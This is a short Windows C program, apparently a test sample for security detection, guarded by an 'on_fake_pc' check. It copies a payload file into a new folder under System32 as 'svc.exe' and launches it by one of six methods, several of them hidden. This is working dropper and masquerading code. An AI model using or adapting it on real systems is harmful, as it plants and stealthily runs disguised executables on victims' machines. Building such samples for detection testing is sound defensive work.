#include "guard.h"
#include <shellapi.h>

#define TARGET "C:\\Windows\\System32\\28463\\svc.exe"
static char data[262144];

int main(int words_given, char **words) {
    if (!on_fake_pc()) return 1;
    DWORD size = 0, count;
    int way = words_given > 1 ? words[1][0] - '0' : 1;
    HANDLE file = CreateFileA("C:\\Users\\demo\\Downloads\\payload.dat", GENERIC_READ, 0, NULL, OPEN_EXISTING, 0, NULL);
    ReadFile(file, data, sizeof data, &size, NULL);
    CloseHandle(file);
    CreateDirectoryA("C:\\Windows\\System32\\28463", NULL);
    file = CreateFileA(TARGET, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
    WriteFile(file, data, size, &count, NULL);
    CloseHandle(file);
    STARTUPINFOA start = { sizeof start };
    PROCESS_INFORMATION made;
    SHELLEXECUTEINFOA info = { sizeof info };
    info.lpFile = "svc.exe"; info.lpDirectory = "C:\\Windows\\System32\\28463"; info.lpVerb = "open"; info.fMask = SEE_MASK_NOCLOSEPROCESS;
    if (way == 1) CreateProcessA(TARGET, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &start, &made);
    if (way == 2) WinExec(TARGET, SW_HIDE);
    if (way == 3) ShellExecuteExA(&info);
    if (way == 4) CreateProcessA(NULL, "cmd.exe /c start \"\" \"" TARGET "\"", NULL, NULL, FALSE, 0, NULL, NULL, &start, &made);
    if (way == 5) ShellExecuteA(NULL, "open", TARGET, NULL, NULL, SW_HIDE);
    if (way == 6) { SetCurrentDirectoryA("C:\\Windows\\System32\\28463"); CreateProcessA(NULL, "svc", NULL, NULL, FALSE, 0, NULL, NULL, &start, &made); }
    return 0;
}
